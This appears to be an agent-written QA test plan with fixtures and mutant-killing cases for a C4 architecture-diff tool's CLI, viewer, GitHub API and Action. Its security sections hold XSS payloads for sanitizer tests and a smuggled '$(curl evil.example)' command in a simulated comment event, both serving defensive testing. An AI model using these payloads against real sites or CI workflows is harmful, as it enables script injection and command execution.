# 03c. Independent Test Plan & Fixtures — `c1-c3-studio` (`contrapunctum` v0.1)

> **Stage 3B (`4_Arch_UX_QA`) · Owner:** `qa-agent`  
> **Upstream Human Gate Verified:** [`02b-epic-prd.md`](./02b-epic-prd.md) is `status: approved` (`approved_by: human`) in `bizwf board`.  
> **Black-Box Independence:** Authored strictly from [`02b-epic-prd.md`](./02b-epic-prd.md), [`01-destination-document.md`](./01-destination-document.md), [`AGENTS.md`](../../../AGENTS.md), [`package.json`](../../../package.json), [`tsconfig.json`](../../../tsconfig.json), and [`tests/architecture-boundaries.test.ts`](../../../tests/architecture-boundaries.test.ts). Zero implementation files under `internal/adapters/*` or `src/*` were read.  
> **Target Verification Baseline:** `pnpm run verify` (`biome check . && tsc --noEmit && vitest run`)

---

## 1. Acceptance Criteria Traceability Matrix (`AC-1..AC-12`)

| AC ID | User Stories | Primary Package / Surface | Fixture IDs | Mutant-Killing Focus | Exact `SEiT` Verification Oracle |
|---|---|---|---|---|---|
| `AC-1` | `US-1`, `US-2` | `packages/core` (Semantic Differ) | `FIX-AC1-BASE`, `FIX-AC1-HEAD` | Tie-break order, 2-hop exclusion, self-loop, `SourceRange` | `pnpm exec vitest run tests/core/semantic-diff.test.ts` |
| `AC-2` | `US-1` | `packages/cli` (`check --json`) | `FIX-AC2-REPO` | `ignoreGlobs`, exit `1` vs `2`, deterministic sort, `<200ms` | `pnpm exec vitest run tests/cli/check-drift.test.ts` |
| `AC-3` | `US-2` | `packages/svg` (`diff` WASM SVG) | `FIX-AC3-30NODE` | Byte-identical output, Okabe-Ito + badges, `<300ms`, `json0` | `pnpm exec vitest run tests/svg/delta-svg.test.ts` |
| `AC-4` | `US-3` | `packages/viewer` (Web Worker) | `FIX-AC4-PR42` | Monotonic `requestId` cancellation, `<150ms` bundle hydration | `pnpm exec vitest run tests/viewer/worker-compiler.test.ts` |
| `AC-5` | `US-2`, `US-3`, `US-5` | `packages/viewer` (Canvas & Dynamic) | `FIX-AC5-CANVAS` | `base` coordinate lock, collision nudging, `dynamic view` opacity | `pnpm exec vitest run tests/viewer/canvas-navigation.test.ts` |
| `AC-6` | `US-5` | `packages/viewer` (Tour HUD & A11y) | `FIX-AC6-TOUR` | Bounds clamping, textarea key guard, `aria-live`, reduced motion | `pnpm exec vitest run tests/viewer/guided-tour.test.ts` |
| `AC-7` | `US-4` | `packages/core` & `viewer` (Partitioner) | `FIX-AC7-PATCH` | Off-by-one hunk boundary, `LEFT` deleted lines, tray badges | `pnpm exec vitest run tests/core/review-partitioner.test.ts` |
| `AC-8` | `US-4` | `packages/viewer` (PR Review Submit) | `FIX-AC8-REVIEW` | `commit_id` pinning, multi-line range, `422`/`401` draft retention | `pnpm exec vitest run tests/viewer/review-submit.test.ts` |
| `AC-9` | `US-3` | `packages/workspace` (`GitHubAPIFS`) | `FIX-AC9-API` | `<=25` req budget, `ETag`, `truncated: true` walk, 0 retries on `429` | `pnpm exec vitest run tests/workspace/github-apifs.test.ts` |
| `AC-10` | `US-3`, `US-4` | `packages/viewer` (AppSec & CSP) | `FIX-AC10-XSS` | `localStorage` zero-write, CSP directives, encoded XSS/SVG strip | `pnpm exec vitest run tests/viewer/security-hygiene.test.ts` |
| `AC-11` | `US-6` | `.github/workflows/` & Action | `FIX-AC11-EVENTS` | SHA-pinned actions, `permissions: {}`, `env:` injection guard | `pnpm exec vitest run tests/cli/github-actions-security.test.ts` |
| `AC-12` | `US-7` | `packages/workspace` & Repo Guardrails | `FIX-AC12-GIT` | Zero checkout mutation, `<=4` port methods, `packages/core` purity | `pnpm run verify` |

---

## 2. Detailed Test Fixtures, Mutant Killers & Oracles

### AC-1 — Pure Semantic Graph Diffing, Rename Matching & 1-Hop Blast Radius (`US-1`, `US-2`)

#### Deterministic Input Payload (`FIX-AC1-BASE` & `FIX-AC1-HEAD`)
```json
{
  "base": {
    "ref": "base-sha-001",
    "elements": [
      { "fqn": "c1.sys", "kind": "system", "title": "Contrapunctum", "parentFqn": null, "tags": [], "metadata": {}, "sourceRange": { "file": "arch/model.c4", "startLine": 1, "endLine": 25 } },
      { "fqn": "c1.sys.c2.api", "kind": "container", "title": "API", "parentFqn": "c1.sys", "tags": ["core"], "metadata": {}, "sourceRange": { "file": "arch/model.c4", "startLine": 3, "endLine": 20 } },
      { "fqn": "c1.sys.c2.api.c3.auth", "kind": "component", "title": "Auth v1", "parentFqn": "c1.sys.c2.api", "tags": ["security"], "metadata": { "source": ["src/auth/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 5, "endLine": 8 } },
      { "fqn": "c1.sys.c2.api.c3.billing", "kind": "component", "title": "Billing", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/billing/index.ts", "src/billing/types.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 9, "endLine": 12 } },
      { "fqn": "c1.sys.c2.api.c3.ledger", "kind": "component", "title": "Ledger", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/ledger/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 13, "endLine": 15 } },
      { "fqn": "c1.sys.c2.api.c3.audit", "kind": "component", "title": "Audit", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/audit/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 16, "endLine": 18 } },
      { "fqn": "c1.sys.c2.api.c3.reporting", "kind": "component", "title": "Reporting", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/reporting/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 19, "endLine": 21 } }
    ],
    "relations": [
      { "source": "c1.sys.c2.api.c3.auth", "target": "c1.sys.c2.api.c3.billing", "kind": "calls", "title": "Check quota", "sourceRange": { "file": "arch/model.c4", "startLine": 22, "endLine": 22 } },
      { "source": "c1.sys.c2.api.c3.ledger", "target": "c1.sys.c2.api.c3.audit", "kind": "emits", "title": "Log entry", "sourceRange": { "file": "arch/model.c4", "startLine": 23, "endLine": 23 } },
      { "source": "c1.sys.c2.api.c3.audit", "target": "c1.sys.c2.api.c3.reporting", "kind": "feeds", "title": "Daily rollup", "sourceRange": { "file": "arch/model.c4", "startLine": 24, "endLine": 24 } }
    ]
  },
  "head": {
    "ref": "head-sha-002",
    "elements": [
      { "fqn": "c1.sys", "kind": "system", "title": "Contrapunctum", "parentFqn": null, "tags": [], "metadata": {}, "sourceRange": { "file": "arch/model.c4", "startLine": 1, "endLine": 28 } },
      { "fqn": "c1.sys.c2.api", "kind": "container", "title": "API", "parentFqn": "c1.sys", "tags": ["core"], "metadata": {}, "sourceRange": { "file": "arch/model.c4", "startLine": 3, "endLine": 23 } },
      { "fqn": "c1.sys.c2.api.c3.auth", "kind": "component", "title": "Auth v2", "parentFqn": "c1.sys.c2.api", "tags": ["security", "oauth"], "metadata": { "source": ["src/auth/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 5, "endLine": 8 } },
      { "fqn": "c1.sys.c2.api.c3.payments", "kind": "component", "title": "Payments", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/billing/index.ts", "src/billing/types.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 9, "endLine": 12 } },
      { "fqn": "c1.sys.c2.api.c3.ledger", "kind": "component", "title": "Ledger", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/ledger/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 13, "endLine": 15 } },
      { "fqn": "c1.sys.c2.api.c3.audit", "kind": "component", "title": "Audit", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/audit/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 16, "endLine": 18 } },
      { "fqn": "c1.sys.c2.api.c3.reporting", "kind": "component", "title": "Reporting", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/reporting/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 19, "endLine": 21 } },
      { "fqn": "c1.sys.c2.api.c3.worker", "kind": "component", "title": "Worker", "parentFqn": "c1.sys.c2.api", "tags": [], "metadata": { "source": ["src/worker/index.ts"] }, "sourceRange": { "file": "arch/model.c4", "startLine": 22, "endLine": 24 } }
    ],
    "relations": [
      { "source": "c1.sys.c2.api.c3.auth", "target": "c1.sys.c2.api.c3.payments", "kind": "calls", "title": "Check quota", "sourceRange": { "file": "arch/model.c4", "startLine": 25, "endLine": 25 } },
      { "source": "c1.sys.c2.api.c3.payments", "target": "c1.sys.c2.api.c3.worker", "kind": "enqueues", "title": "Dispatch", "sourceRange": { "file": "arch/model.c4", "startLine": 26, "endLine": 26 } },
      { "source": "c1.sys.c2.api.c3.ledger", "target": "c1.sys.c2.api.c3.audit", "kind": "emits", "title": "Log entry", "sourceRange": { "file": "arch/model.c4", "startLine": 27, "endLine": 27 } },
      { "source": "c1.sys.c2.api.c3.audit", "target": "c1.sys.c2.api.c3.reporting", "kind": "feeds", "title": "Daily rollup", "sourceRange": { "file": "arch/model.c4", "startLine": 28, "endLine": 28 } }
    ]
  }
}
```

#### Expected Output Fixture
- `c1.sys.c2.api.c3.auth`: `status: "modified"` (`title` and `tags` changed), `sourceRange` preserved (`startLine: 5, endLine: 8`).
- `c1.sys.c2.api.c3.payments`: `status: "renamed"`, `previousFqn: "c1.sys.c2.api.c3.billing"`.
- `c1.sys.c2.api.c3.worker`: `status: "added"`.
- `c1.sys.c2.api.c3.ledger`, `c3.audit`, `c3.reporting`: `status: "unchanged"`.
- Relation `c3.auth -> c3.payments` (`calls`, `"Check quota"`): `status: "unchanged"` (zero spurious remove+add).
- Relation `c3.payments -> c3.worker` (`enqueues`, `"Dispatch"`): `status: "added"`.
- `blastRadius1Hop`: includes changed nodes (`c3.auth`, `c3.payments`, `c3.worker`) and enclosing parent (`c2.api`, `c1.sys`); excludes 2-hop/disconnected `c3.reporting`.

#### Boundary & Mutant-Killing Cases
- **M1.1 Deterministic Tie-Breaking:** Unmatched `base` element `c3.old` (`kind: "component"`, `source: ["a.ts", "b.ts"]`) vs. two unmatched `head` elements: `c3.beta` (`kind: "container"`, `source: ["a.ts"]`, Jaccard `0.5`) and `c3.alpha` (`kind: "component"`, `source: ["a.ts"]`, Jaccard `0.5`). Must match `c3.alpha` (matching `kind`). When `kind` also ties, must pick lexically smallest `fqn`. Exact anchor match (`1.0`) must always beat partial Jaccard (`< 1.0`).
- **M1.2 Self-Loop & 2-Hop Exclusion:** A self-loop `c3.auth -> c3.auth` on a changed node must appear once in 1-hop induced edges without infinite recursion; a 2-hop neighbor (`c3.reporting`) must NOT appear in `blastRadius1Hop`.
- **M1.3 `SourceRange` Integrity:** Stripping or zeroing `startLine`/`endLine` on any diffed element or relation must fail the test.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/core/semantic-diff.test.ts
```

---

### AC-2 — Deterministic Two-Way Drift Gate `contrapunctum check --json` (`US-1`)

#### Deterministic Input Payload (`FIX-AC2-REPO`)
A temporary 30-node / 50-file repository fixture containing:
- `contrapunctum.config.json`:
  ```json
  {
    "coveredGlobs": ["src/**/*.ts"],
    "ignoreGlobs": ["**/*.test.ts", "src/generated/**"]
  }
  ```
- `architecture/model.c4` defining 30 elements where C3 components anchor all non-ignored `src/**/*.ts` files.

#### Expected Output Fixture
1. **Valid repo:** Exit code `0`, wall-clock `<200ms`, `stderr` has zero JSON, `stdout` parses cleanly as:
   ```json
   {
     "schemaVersion": "1.0",
     "ok": true,
     "ref": "HEAD",
     "counts": { "errors": 0, "warnings": 0 },
     "diagnostics": []
   }
   ```
2. **Forward drift (`DANGLING_SOURCE`):** Delete `src/billing/index.ts` (referenced by `c3.billing` at `architecture/model.c4:11`) -> Exit code `1`, `ok: false`, `diagnostics` contains `{ "code": "DANGLING_SOURCE", "file": "architecture/model.c4", "line": 11 }`.
3. **Reverse drift (`UNMAPPED_FILE`):** Create `src/orphan/handler.ts` -> Exit code `1`, `ok: false`, `diagnostics` contains `{ "code": "UNMAPPED_FILE", "file": "src/orphan/handler.ts" }`.

#### Boundary & Mutant-Killing Cases
- **M2.1 `ignoreGlobs` Precedence:** Adding `src/generated/client.ts` and `src/billing/index.test.ts` MUST still exit `0` with `diagnostics: []`.
- **M2.2 Exit Code Separation (`1` vs `2`):** Invalid `.c4` syntax exits `1`; unknown CLI flag `--invalid-flag` or missing ref `contrapunctum check --ref does-not-exist` exits `2`.
- **M2.3 Deterministic Diagnostic Sort & `stdout` Purity:** Injecting both `UNMAPPED_FILE` (`src/z.ts`) and `DANGLING_SOURCE` (`architecture/model.c4:11`) produces `diagnostics` sorted strictly by `(file, line, code)` regardless of `readdir` order, with zero non-JSON log lines on `stdout`.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/cli/check-drift.test.ts
```

---

### AC-3 — Headless WASM Graphviz PR Delta SVG Export (`US-2`)

#### Deterministic Input Payload (`FIX-AC3-30NODE`)
30-node LikeC4 model (`base` vs `head` commits) where `head` adds exactly 1 relationship: `c3.gateway -> c3.cache` (`"reads"`).

#### Expected Output Fixture
Running `contrapunctum diff base..head --format svg --layout-bundle /tmp/bundle.json`:
- Completes in `<300ms` with zero Chromium/Playwright child processes.
- Output SVG contains `<svg`, `c3.gateway`, `c3.cache`, their 1-hop neighbors, and minimal enclosing containers — and omits unrelated 2-hop/disconnected nodes from the 30-node model.
- Output SVG includes explicit background/text/stroke colors meeting WCAG AA `>= 4.5:1` contrast, Okabe-Ito diff colors, and non-color glyph badges (`+` for added edge/node).
- `/tmp/bundle.json` is valid JSON containing `json0` node and edge coordinates.

#### Boundary & Mutant-Killing Cases
- **M3.1 Byte-Identical Determinism:** Running `contrapunctum diff base..head` twice (and with reversed `.c4` file discovery order) produces identical SHA-256 digests of the emitted SVG.
- **M3.2 Non-Color Cue & Contrast Guard:** An SVG missing the `+`/`-`/`~`/`→` badge or using `fill="none"` without explicit dark/light-safe text/background fails the oracle.
- **M3.3 Zero-Delta (`base..base`):** Diffing identical refs emits a valid, non-crashing SVG and exits `0`.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/svg/delta-svg.test.ts
```

---

### AC-4 — Zero-Backend Web Worker Dual-Ref Compilation (`US-3`)

#### Deterministic Input Payload (`FIX-AC4-PR42`)
- SPA route `/gh/acme/widget/pull/42` backed by mocked `fetch` responses for `pulls/42`, `pulls/42/files`, `git/trees`, and `git/blobs`, plus an optional pre-computed `layout-bundle.json` fixture.

#### Expected Output Fixture
- All LikeC4 compilation and Graphviz layout execute inside the dedicated Web Worker (`postMessage` progress events: `fetching -> parsing -> diffing -> layout -> ready`).
- Zero network requests to any origin outside `'self'` and `https://api.github.com`.
- Warm reload of cached `(acme/widget, base_sha, head_sha)` renders interactive `C1 → C3` in `<1s`.
- When `layout-bundle.json` is present, initial canvas hydrates in `<150ms` asynchronously before worker completion.

#### Boundary & Mutant-Killing Cases
- **M4.1 Monotonic `requestId` Cancellation:** Dispatch `requestId: 1` (mocked 200ms delay) followed immediately by `requestId: 2` (20ms delay). When `requestId: 1` resolves later, its payload MUST be discarded and `requestId: 2` remains active.
- **M4.2 Malformed `.c4` Worker Isolation:** Invalid `.c4` syntax in `head` transitions UI to an actionable error banner without crashing the Worker or leaving an infinite loading state.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/viewer/worker-compiler.test.ts
```

---

### AC-5 — Layout-Stable Diff Canvas, `C1 → C3` Drill-Down & `dynamic view` Stepping (`US-2`, `US-3`, `US-5`)

#### Deterministic Input Payload (`FIX-AC5-CANVAS`)
- Compiled `ArchSnapshot` diff with `C1 -> C2 -> C3` hierarchy, `base` `json0` node positions (`{ "c3.auth": { x: 100, y: 200 }, "c3.ledger": { x: 400, y: 200 } }`), 2 `added` nodes (`c3.workerA`, `c3.workerB`), and a 4-step `dynamic view`.

#### Expected Output Fixture
- Toggling to *Full-View Diff Mode* keeps `c3.auth` at `(100, 200)` and `c3.ledger` at `(400, 200)` (`delta === 0`).
- Clicking `C1` -> `C2` -> `C3` updates breadcrumb stack to `["C1", "C2", "C3"]`; clicking `C1` in breadcrumb restores `C1` tier and pops `C2`, `C3`.
- Stepping `dynamic view` (`step 1 -> step 2`) preserves all node `(x, y)` coordinates, applies `opacity: 1` to active source/target/edge and `opacity: 0.2` to inactive elements, and invokes `fitBounds` on the active pair.

#### Boundary & Mutant-Killing Cases
- **M5.1 Coordinate Reshuffle Killer:** Any change to `unchanged` or `removed` node `(x, y)` in Full-View Diff Mode or during `dynamic view` stepping fails the assertion.
- **M5.2 Added-Node Collision Nudging:** Two `added` nodes (`c3.workerA`, `c3.workerB`) sharing the same neighbor centroid MUST resolve to distinct non-overlapping `(x, y)` bounding boxes.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/viewer/canvas-navigation.test.ts
```

---

### AC-6 — Guided Presentation Tour HUD & Accessibility (`US-5`)

#### Deterministic Input Payload (`FIX-AC6-TOUR`)
`contrapunctum.config.json` defining a 3-step `tours` array:
1. `{ view: "c1_context", notes: "System overview" }`
2. `{ view: "c2_api", targetFqn: "c1.sys.c2.api.c3.auth", notes: "Auth component" }`
3. `{ view: "login_flow", dynamicStep: 2, notes: "Token exchange" }`

#### Expected Output Fixture
- `ArrowRight` advances `1/3 -> 2/3 -> 3/3`; `ArrowLeft` rewinds; `Space` toggles play/pause; `Esc` exits Tour mode.
- Step 2 displays `"2 / 3"`, `"Auth component"`, and syncs the `PanelHost` C3 source drawer to `c3.auth`'s `metadata.source`.
- `aria-live="polite"` region announces each step change; `prefers-reduced-motion: reduce` disables animated camera duration (`0ms`).

#### Boundary & Mutant-Killing Cases
- **M6.1 Boundary Clamping:** `ArrowLeft` at step `1/3` stays at `1/3`; `ArrowRight` at step `3/3` stays at `3/3` without wraparound or `undefined` step access.
- **M6.2 Input Focus Guard:** Pressing `Space` or `ArrowRight` while focused inside a `<textarea>` or `<input>` (e.g., review comment box) MUST NOT advance/pause the tour.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/viewer/guided-tour.test.ts
```

---

### AC-7 — C3 Source/Diff Hunk Drawer & Deterministic Comment Partitioning (`US-4`)

#### Deterministic Input Payload (`FIX-AC7-PATCH`)
Unified diff patches for PR #42:
- `architecture/model.c4`: hunk `@@ -10,5 +10,7 @@` (new lines `10..16` changed; lines `1..5` unchanged).
- `src/billing/index.ts`: hunk `@@ -10,4 +10,6 @@` (`+` lines at `RIGHT` `12..14`; `-` deleted line at `LEFT` `11`).
- Three draft comments:
  - `draftA`: `{ file: "architecture/model.c4", line: 14, side: "RIGHT", fqn: "c1.sys.c2.api.c3.billing", body: "Rename rationale?" }`
  - `draftB`: `{ file: "src/billing/index.ts", line: 12, side: "RIGHT", fqn: "c1.sys.c2.api.c3.billing", body: "Guard null amount" }`
  - `draftC`: `{ file: "architecture/model.c4", line: 2, side: "RIGHT", fqn: "c1.sys", body: "Check C1 boundary" }`

#### Expected Output Fixture
- Selecting `c3.billing` opens `PanelHost` right drawer (`360–520px` width on `1280×800`) showing `src/billing/index.ts` hunks with line numbers.
- Partitioner output:
  - `draftA` -> `placement: "inline"`, badge `"Inline Thread"`.
  - `draftB` -> `placement: "inline"`, badge `"Inline Thread"`.
  - `draftC` -> `placement: "summary"`, badge `"Summary-Attached"`, formatted line `[C4: c1.sys @ architecture/model.c4:2]`.

#### Boundary & Mutant-Killing Cases
- **M7.1 Off-by-One Hunk Boundary:** Lines `9` and `17` on `src/billing/index.ts` (adjacent to `10..15` hunk) MUST classify as `"summary"`, never `"inline"`.
- **M7.2 Deleted Line `LEFT` Side:** Comment on deleted line `11` (`-`) in `src/billing/index.ts` MUST classify as `"inline"` with `side: "LEFT"`.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/core/review-partitioner.test.ts
```

---

### AC-8 — Native GitHub Pull Request Review Submission (`US-4`)

#### Deterministic Input Payload (`FIX-AC8-REVIEW`)
Staged drafts (`draftA`, `draftB`, `draftC` from `FIX-AC7-PATCH`), verdict `"REQUEST_CHANGES"`, `head.sha = "deadbeef1234567890"`, valid PAT.

#### Expected Output Fixture
Single `POST https://api.github.com/repos/acme/widget/pulls/42/reviews` request with:
- `commit_id: "deadbeef1234567890"`
- `event: "REQUEST_CHANGES"`
- `comments`: exact 2 items (`draftA`, `draftB`) with `{ path, line, side }`
- `body`: contains `"[C4: c1.sys @ https://github.com/acme/widget/blob/deadbeef1234567890/architecture/model.c4#L2]"`
On HTTP `201 Created`, staged drafts clear and UI displays the returned `html_url`.

#### Boundary & Mutant-Killing Cases
- **M8.1 Multi-Line Range:** Draft with `startLine: 11, line: 13, side: "RIGHT"` emits `start_line: 11, start_side: "RIGHT", line: 13, side: "RIGHT"`.
- **M8.2 `422` / `401` Draft Retention:** On HTTP `422` or `401`, staged drafts MUST remain intact in the tray; `401` additionally clears the stored PAT.
- **M8.3 Summary-Only Review:** When `comments` is empty (`0` inline drafts), `body` is non-empty and `comments` is omitted or `[]` so GitHub accepts `REQUEST_CHANGES`.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/viewer/review-submit.test.ts
```

---

### AC-9 — GitHub REST Quota Efficiency & Monorepo Truncation Resilience (`US-3`)

#### Deterministic Input Payload (`FIX-AC9-API`)
1. **15-file `.c4` PR:** `base` and `head` trees contain 15 `.c4` files (12 identical blob SHAs, 3 changed blob SHAs) + 200 unrelated `.png`/`.md` files.
2. **Truncated tree:** `git/trees/{sha}?recursive=1` returns `{ truncated: true, tree: [...] }`, with `architecture/sub/domain.c4` reachable via non-recursive `git/trees/{subtreeSha}`.
3. **Rate limit:** `GET /repos/acme/widget/pulls/42` returns HTTP `403` with `X-RateLimit-Remaining: 0` and `X-RateLimit-Reset: 1795865000`.

#### Expected Output Fixture
- Cold load of the 15-file `.c4` PR completes in `<= 25` GitHub REST requests (each shared blob SHA fetched once; unrelated `.png`/`.md` blobs skipped).
- Subsequent mutable endpoint requests include `If-None-Match` (`ETag`) header.
- `truncated: true` falls back to bounded non-recursive subtree walks and discovers `architecture/sub/domain.c4`.
- `403`/`429` rate limit stops immediately with `0` retries and renders reset countdown + PAT prompt.

#### Boundary & Mutant-Killing Cases
- **M9.1 Retry Storm Killer:** Mock server asserts `callCount === 1` on `403`/`429` (no exponential backoff retry loop).
- **M9.2 Truncation Completeness:** Missing `architecture/sub/domain.c4` under `truncated: true` fails the test.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/workspace/github-apifs.test.ts
```

---

### AC-10 — Client Credential Hygiene & XSS/SVG Hardening (`US-3`, `US-4`)

#### Deterministic Input Payload (`FIX-AC10-XSS`)
- PAT string: `"fixture_pat_test_value_999"`
- Malicious `.c4` description & SVG strings:
  1. `<script>alert(1)</script>`
  2. `<svg><foreignObject><body onload="alert(1)"></body></foreignObject></svg>`
  3. `<img src=x OnErRoR=alert(1)>`
  4. `<a href="java&#x09;script:alert(1)">link</a>`

#### Expected Output Fixture
- Default PAT entry: `localStorage.length === 0`, `sessionStorage.length === 0`, URL and `console.*` spies contain zero occurrences of `"fixture_pat_test_value_999"`.
- Explicit `sessionStorage` opt-in writes only to `sessionStorage` (never `localStorage`) and clears on logout or `401`.
- CSP policy contains `default-src 'self'`, `script-src 'self' 'wasm-unsafe-eval'`, `connect-src 'self' https://api.github.com`, `object-src 'none'`, `frame-ancestors 'none'`.
- All 4 XSS payloads are stripped/neutralized before DOM insertion.

#### Boundary & Mutant-Killing Cases
- **M10.1 Encoded/Mixed-Case XSS:** Mixed-case `<ScRiPt>`, `OnErRoR=`, and control-char `java&#x09;script:` MUST NOT survive sanitization.
- **M10.2 `localStorage` Leakage:** Any write of PAT to `localStorage` fails immediately.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/viewer/security-hygiene.test.ts
```

---

### AC-11 — Hardened GitHub Action & Allowlisted Slash Commands (`US-6`)

#### Deterministic Input Payload (`FIX-AC11-EVENTS`)
Repository `.github/workflows/*.yml` files + simulated `issue_comment` events:
- `EVT-NON-PR`: `issue.pull_request` undefined, body `"/c4 diff"`.
- `EVT-UNAUTH-ASSOC`: `author_association: "NONE"`, body `"/c4 diff"`.
- `EVT-READ-ONLY`: `author_association: "COLLABORATOR"`, live permission `"read"`, body `"/c4 impact"`.
- `EVT-AUTH-INJECT`: `author_association: "COLLABORATOR"`, live permission `"write"`, body `"/c4 impact $(curl evil.example)"`.

#### Expected Output Fixture
- `pull_request` workflow has top-level `permissions: {}`, job `contents: read`, `persist-credentials: false`, SHA-pinned `uses: ...@<40-hex>`, and zero `secrets.*`.
- `issue_comment` workflow has zero `${{ github.event.comment.body }}` in `run:` steps and zero `pnpm install` on fork code.
- `EVT-NON-PR`, `EVT-UNAUTH-ASSOC`, `EVT-READ-ONLY` exit cleanly with zero PR comments posted.
- `EVT-AUTH-INJECT` does not execute `$(curl ...)` and posts sanitized summary + Studio deep link.

#### Boundary & Mutant-Killing Cases
- **M11.1 Mutable Action Tag:** Any `uses: owner/action@v4` (non-40-char SHA) fails static workflow audit.
- **M11.2 Shell Injection Mutant:** Any `${{ github.event.comment.body }}` inside `run:` fails static workflow audit.

#### Verification Oracle (`SEiT`)
```bash
pnpm exec vitest run tests/cli/github-actions-security.test.ts
```

---

### AC-12 — Local Offline Preview & Pure Domain Architecture Guardrails (`US-7`)

#### Deterministic Input Payload (`FIX-AC12-GIT`)
Temporary Git repository with `main` and `HEAD` commits + uncommitted dirty file `UNCOMMITTED.tmp` in working tree.

#### Expected Output Fixture
- `LocalGitFS` resolves `main` and `HEAD` via `git ls-tree` + `git cat-file --batch` without modifying `UNCOMMITTED.tmp` or `git status`.
- `contrapunctum view main..HEAD --port 0 --no-open` serves SPA offline and exits cleanly on `SIGINT`/`SIGTERM`.
- `tests/architecture-boundaries.test.ts` verifies:
  - Zero `node:*`, `window`, `document`, `fetch`, or adapter imports in `packages/core/src/**/*.ts` (excluding `*.test.ts`).
  - Every interface in `packages/core/src/ports.ts` has `<= 4` methods.
- `pnpm run verify` (`biome check . && tsc --noEmit && vitest run`) exits `0`.

#### Boundary & Mutant-Killing Cases
- **M12.1 Port ISP Violation:** An interface in `ports.ts` with `5` methods MUST fail `architecture-boundaries.test.ts`.
- **M12.2 Core Purity Violation:** Importing `node:fs` or `fetch` inside `packages/core/src/**` MUST fail `architecture-boundaries.test.ts`.

#### Verification Oracle (`SEiT`)
```bash
pnpm run verify
```
